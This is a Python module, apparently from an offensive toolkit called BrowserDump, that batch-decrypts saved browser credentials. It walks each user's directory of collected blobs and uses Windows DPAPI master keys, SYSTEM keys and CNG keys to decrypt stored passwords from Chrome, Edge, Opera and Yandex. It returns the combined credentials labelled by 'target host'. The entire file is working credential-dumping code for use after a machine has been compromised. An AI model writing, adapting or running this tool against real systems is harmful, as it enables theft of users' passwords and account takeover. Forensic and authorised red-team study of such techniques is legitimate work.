"""BrowserDump — Batch decryption of all Chromium browsers via direct imports.

Replaces backup_key/batch_extract.py's subprocess approach with direct function calls.
Firefox is excluded (different crypto scheme).
"""

import sys
from pathlib import Path

_modules = str(Path(__file__).resolve().parent.parent / "modules")
sys.path.insert(0, _modules)

from chrome.chrome_extract import extract as chrome_extract
from edge.edge_extract import extract as edge_extract
from opera.opera_extract import extract as opera_extract
from yandex.yandex_extract import extract as yandex_extract


CHROMIUM_BROWSERS = {
    "chrome": chrome_extract,
    "edge": edge_extract,
    "opera": opera_extract,
}


def batch_extract(
    blobs_dir: str | Path,
    masterkeys_path: str | Path,
    system_mk_path: str | Path | None = None,
    cng_key_path: str | Path | None = None,
    verbose: bool = False,
    host: str = "",
) -> list[dict]:
    """Decrypt all Chromium browsers (Chrome, Edge, Opera, Yandex) for all users.

    Scans blobs_dir for user directories, then for each browser subdirectory
    calls the appropriate extract() function.

    Args:
        blobs_dir: Path to blobs root (containing user subdirectories).
        masterkeys_path: Path to master keys file ({GUID}:hex format).
        system_mk_path: Optional SYSTEM master keys file (for Chrome/Edge v20).
        cng_key_path: Optional CNG SystemKeys path (for Chrome v20).
        verbose: Print progress.
        host: Target host identifier.

    Returns:
        Combined list of credential dicts from all browsers.
    """
    blobs_dir = Path(blobs_dir).resolve()
    masterkeys_path = Path(masterkeys_path).resolve()

    all_results: list[dict] = []

    for user_dir in sorted(blobs_dir.iterdir()):
        if not user_dir.is_dir() or user_dir.name.startswith("."):
            continue
        user_name = user_dir.name

        # Chromium browsers (Chrome, Edge, Opera)
        for browser_name, extract_fn in CHROMIUM_BROWSERS.items():
            browser_dir = user_dir / browser_name
            if not (browser_dir / "Local State").is_file():
                continue

            try:
                kwargs = {
                    "blobs_dir": str(user_dir),
                    "masterkeys_path": str(masterkeys_path),
                    "verbose": verbose,
                    "host": host,
                }
                # Chrome v20 needs system-mk + cng-key
                if browser_name == "chrome" and system_mk_path and cng_key_path:
                    kwargs["system_mk_path"] = str(system_mk_path)
                    kwargs["cng_key_path"] = str(cng_key_path)
                elif browser_name == "edge" and system_mk_path:
                    kwargs["system_mk_path"] = str(system_mk_path)

                results = extract_fn(**kwargs)
                all_results.extend(results)
                if verbose:
                    print("[OK] %s/%s: %d credentials" % (user_name, browser_name, len(results)))
            except (SystemExit, Exception) as e:
                if verbose:
                    print("[!] %s/%s: %s" % (user_name, browser_name, e), file=sys.stderr)

        # Yandex
        ya_dir = user_dir / "yandex"
        ya_db = ya_dir / "Ya Passman Data"
        ya_local_state = ya_dir / "Local State"
        if ya_db.is_file() and ya_local_state.is_file():
            try:
                # For Yandex we need to figure out the key A from Local State
                # Using the masterkeys file approach
                from lib.dpapi import parse_masterkeys_file, mk_lines_to_dict, extract_dpapi_blob, dpapi_decrypt, HAS_DPAPICK3

                mk_lines = parse_masterkeys_file(masterkeys_path)
                key_a = None

                if HAS_DPAPICK3:
                    mk_dict = mk_lines_to_dict(mk_lines)
                    blob = extract_dpapi_blob(str(ya_local_state))
                    dec = dpapi_decrypt(blob, mk_dict)
                    if dec and len(dec) >= 32:
                        key_a = dec[:32]

                if key_a is not None:
                    results = yandex_extract(
                        db_path=str(ya_db),
                        key_a_hex=key_a.hex(),
                        host=host,
                        user=user_name,
                        verbose=verbose,
                    )
                    all_results.extend(results)
                    if verbose:
                        print("[OK] %s/yandex: %d credentials" % (user_name, len(results)))
                elif verbose:
                    print("[!] %s/yandex: could not derive key A from Local State" % user_name, file=sys.stderr)
            except (SystemExit, Exception) as e:
                if verbose:
                    print("[!] %s/yandex: %s" % (user_name, e), file=sys.stderr)

    return all_results
